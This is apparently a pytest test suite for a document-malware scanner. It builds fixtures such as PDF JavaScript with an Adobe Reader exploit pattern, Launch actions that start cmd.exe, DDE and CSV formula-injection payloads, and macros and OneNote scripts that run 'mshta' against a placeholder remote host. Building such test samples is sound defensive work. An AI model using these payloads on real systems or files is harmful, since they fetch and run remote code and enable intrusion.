"""Documents, web pages and small files. Every "bad" file here is harmless: made-up addresses (203.0.113.x) and empty stand-ins."""
import base64, io, re, struct, sys, zipfile, zlib
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).parent.parent))
import codes, formats, malpeel, papers

IP = "203.0.113.9"
JS = b"this.exportDataObject({cName:'a.exe',nLaunch:2});util.printf('%45000f',1.1);"
CMD = f"mshta http://{IP}/a"
EXE = b"MZ" + bytes(58) + struct.pack("<I", 64) + b"PE\0\0" + bytes(400)


def pdf(cat=b"", *more):
    objs = [b"<</Type/Catalog/Pages 2 0 R%s>>" % cat, b"<</Type/Pages/Kids[3 0 R]/Count 1>>", b"<</Type/Page/Parent 2 0 R>>", b"null", *more]
    return b"%PDF-1.7\n" + b"".join(b"%d 0 obj\n%s\nendobj\n" % (i, x) for i, x in enumerate(objs, 1)) + b"trailer<</Root 1 0 R>>\n%%EOF"


def stream(d, f=b"", more=b""):
    return b"<<%s/Length %d%s>>stream\n%s\nendstream" % (b"/Filter" + f if f else b"", len(d), more, d)


def pack(parts):
    o = io.BytesIO()
    with zipfile.ZipFile(o, "w", 8) as z:
        for k, v in {"[Content_Types].xml": "<Types/>", **parts}.items(): z.writestr(k, v)
    return o.getvalue()


def why(b, n):
    r = malpeel.analyze(b, n)
    return r["score"], " | ".join(w["reason"] for w in r["why"]), r


OPEN = b"/OpenAction 5 0 R"
H = lambda b: b.hex().encode() + b">"
ESC = JS.replace(b"(", b"\\(").replace(b")", b"\\)")


@pytest.mark.parametrize("objs", [
    [b"<</S/JavaScript/JS(%s)>>" % ESC],
    [b"<</S/JavaScript/JS<%s>>" % H(JS)],
    [b"<</S/JavaScript/JS<feff%s>>" % H(JS.decode().encode("utf-16-be"))],
    [b"<</S/#4aava#53cript/J#53(%s)>>" % ESC],
    [b"<</S/JavaScript/JS 6 0 R>>", stream(zlib.compress(JS), b"/FlateDecode")],
    [b"<</S/JavaScript/JS 6 0 R>>", stream(base64.a85encode(H(zlib.compress(JS))) + b"~>", b"[/ASCII85Decode/ASCIIHexDecode/FlateDecode]")],
    [b"<</S/JavaScript/JS 6 0 R>>", stream(bytes([len(JS) - 1]) + JS + b"\x80", b"/RunLengthDecode")],
    [b"null", stream(zlib.compress(b"5 0 <</S/JavaScript/JS(%s)>>" % ESC), b"/FlateDecode", b"/Type/ObjStm/N 1/First 4")]])
def test_pdf_script_is_read_however_it_is_stored(objs):
    s, w, _ = why(pdf(OPEN, *objs), "a.pdf")
    assert s >= 60 and "known hole in Adobe Reader" in w


def test_pdf_junk_in_front_does_not_hide_it():
    assert why(b"\n" * 500 + b"junk\n" + pdf(OPEN, b"<</S/JavaScript/JS(%s)>>" % ESC), "a.pdf")[0] >= 60


def test_pdf_form_script():
    x = b"<xdp:xdp xmlns:xdp='x'><template><event><script>" + JS + b"</script></event></template></xdp:xdp>"
    assert why(pdf(b"/AcroForm<</XFA 5 0 R>>", stream(zlib.compress(x), b"/FlateDecode")), "a.pdf")[0] >= 60


def test_pdf_starts_a_program_but_opening_a_paper_is_fine():
    assert why(pdf(b"/OpenAction<</S/Launch/Win<</F(cmd.exe)/P(/c x)>>>>"), "a.pdf")[0] >= 60
    assert why(pdf(b"/OpenAction<</S/Launch/F(../report.pdf)>>"), "a.pdf")[0] < 30


def test_pdf_attached_program_comes_out():
    _, w, r = why(pdf(b"/Names<</EmbeddedFiles<</Names[(a)5 0 R]>>>>", b"<</Type/Filespec/F(a.exe)/EF<</F 6 0 R>>>>", stream(zlib.compress(EXE), b"/FlateDecode", b"/Type/EmbeddedFile")), "a.pdf")
    assert "program or script attached" in w and any("a.exe" in x["how"] for x in r["layers"])


def test_pdf_too_big_to_read_is_never_called_clean():
    z = zlib.compress(zlib.compress(bytes(80_000_000), 9), 9)
    assert why(pdf(b"", stream(z, b"[/FlateDecode/FlateDecode]")), "a.pdf")[2]["missed"]


@pytest.mark.parametrize("cat,more", [(b"", []), (b"/OpenAction[3 0 R/Fit]", []), (b"/AcroForm<</Fields[]>>", [b"<</S/JavaScript/JS(AFNumber_Format\\(2,0,0,0,\"\",true\\);)>>"]),
                                      (b"", [b"<</S/URI/URI(https://www.wikipedia.org/)>>"])])
def test_ordinary_pdfs_stay_clean(cat, more):
    assert why(pdf(cat, *more), "a.pdf")[0] < 30


REL = '<Relationships><Relationship Id="r1" Type="http://x/relationships/%s" Target="%s" TargetMode="External"/></Relationships>'


@pytest.mark.parametrize("kind,target,least", [("attachedTemplate", f"http://{IP}/a.dotm", 60), ("oleObject", f"mhtml:http://{IP}/a.html!x-usc:http://{IP}/a.html", 60), ("image", f"file://{IP}/x", 30)])
def test_word_loads_something_from_outside(kind, target, least):
    assert why(pack({"word/document.xml": "<w:document/>", "word/_rels/settings.xml.rels": REL % (kind, target)}), "a.docx")[0] >= least


@pytest.mark.parametrize("target", ["file:///C:\\Users\\me\\Templates\\a.dotm", "file:///G:\\work\\table.xls", "file://localhost/Users/me/a.png", "../a.dotx"])
def test_a_link_to_the_writers_own_computer_is_fine(target):
    assert why(pack({"word/document.xml": "<w:document/>", "word/_rels/settings.xml.rels": REL % ("attachedTemplate", target)}), "a.docx")[0] < 30


def test_dde_in_word_excel_csv_and_rtf():
    split = f'<w:document><w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k {CMD}"</w:instrText></w:document>'
    assert why(pack({"word/document.xml": split}), "a.docx")[0] >= 60
    assert why(f"a,b\n=cmd|'/c {CMD}'!A0,2\n".encode(), "a.csv")[0] >= 60
    assert why(b'{\\rtf1{\\field{\\*\\fldinst {DDEAUTO c:\\\\\\\\windows\\\\\\\\system32\\\\\\\\cmd.exe "/k ' + CMD.encode() + b'"}}}}', "a.rtf")[0] >= 60


def test_a_damaged_part_does_not_hide_the_rest():
    b = pack({"word/document.xml": "<w:document/>", "word/_rels/settings.xml.rels": REL % ("attachedTemplate", f"http://{IP}/a.dotm")})
    i = zipfile.ZipFile(io.BytesIO(b)).getinfo("word/_rels/settings.xml.rels")
    broken = b[:i.header_offset + 14] + b"\1\2\3\4" + b[i.header_offset + 18:]
    broken = broken.replace(struct.pack("<I", i.CRC), b"\1\2\3\4")
    assert why(broken, "a.docx")[0] >= 60


def test_onenote_file_inside():
    head = bytes.fromhex("e4525c7b8cd8a74daeb15378d02996d3") + bytes(200)
    blob = lambda b: bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac") + struct.pack("<Q", len(b)) + bytes(12) + b
    s, w, r = why(head + blob(b"<html><script>new ActiveXObject('WScript.Shell').Run('" + CMD.encode() + b"')</script>"), "a.one")
    assert s >= 50 and "tucked inside the page" in w and r["layers"]
    assert why(head + blob(b"just a note"), "a.one")[0] < 30


@pytest.mark.parametrize("name,text", [
    ("a.iqy", f"WEB\n1\nhttp://{IP}/a.dat\n"), ("a.jnlp", f"<jnlp codebase='http://{IP}/' href='a'><security><all-permissions/></security><resources><jar href='a.jar'/></resources></jnlp>"),
    ("a.svg", f"<svg xmlns='http://www.w3.org/2000/svg'><foreignObject><iframe src='http://{IP}/'></iframe></foreignObject></svg>")])
def test_small_files_get_a_warning(name, text):
    assert why(text.encode(), name)[0] >= 30


@pytest.mark.parametrize("name,text", [("a.csv", "name,sum\nAnn,=A1+B1\nBob,-5\n"), ("a.url", "[InternetShortcut]\nURL=https://www.wikipedia.org/\n"), ("a.html", "<html><body><h1>Hi</h1><svg><path d='M0 0'/></svg><p onclick='go()'>x</p></body></html>"),
                                       ("a.rtf", "{\\rtf1\\ansi Hello {\\b world}\\par}"), ("a.xml", "<?xml version='1.0'?><note><to>Ann</to></note>")])
def test_ordinary_small_files_stay_clean(name, text):
    assert why(text.encode(), name)[0] < 30


@pytest.mark.parametrize("n,b", [
    ("a.pdf", pdf(b"<<" * 100_000)), ("b.pdf", pdf(b"(" * 200_000)), ("c.pdf", pdf(b"", b"<</JS 5 0 R/S/JavaScript/Length 5 0 R>>stream\nx\nendstream")), ("a.rtf", b"{\\rtf1" + b"{" * 200_000), ("b.rtf", b"{\\rtf1" + b"\\fldinst {a" * 20_000),
    ("a.html", b"<html>" + b"<a onload=\"" * 20_000), ("b.html", b"<html>" + b"<svg " * 40_000), ("a.docx", pack({"word/document.xml": "a", "word/_rels/a.rels": "<Relationship Target=\"" * 50_000})), ("a.csv", b"=cmd|" * 40_000)])
def test_files_made_to_choke_the_scanner_finish_fast(n, b):
    import time
    t = time.time()
    malpeel.analyze(b, n)
    assert time.time() - t < 15


def test_everyday_macros_are_not_unsafe():
    out = {"flags": [], "facts": [], "layers": [], "missed": [], "text": []}
    formats.macro_flags([("M", 'Sub Auto_Open()\nSet d = CreateObject("Scripting.Dictionary")\nEnd Sub')], out)
    assert sum(f[0] for f in out["flags"]) < 30
    out["flags"] = []
    formats.macro_flags([("M", f'Sub AutoOpen()\nShell "{CMD}"\nEnd Sub')], out)
    assert sum(f[0] for f in out["flags"]) >= 60
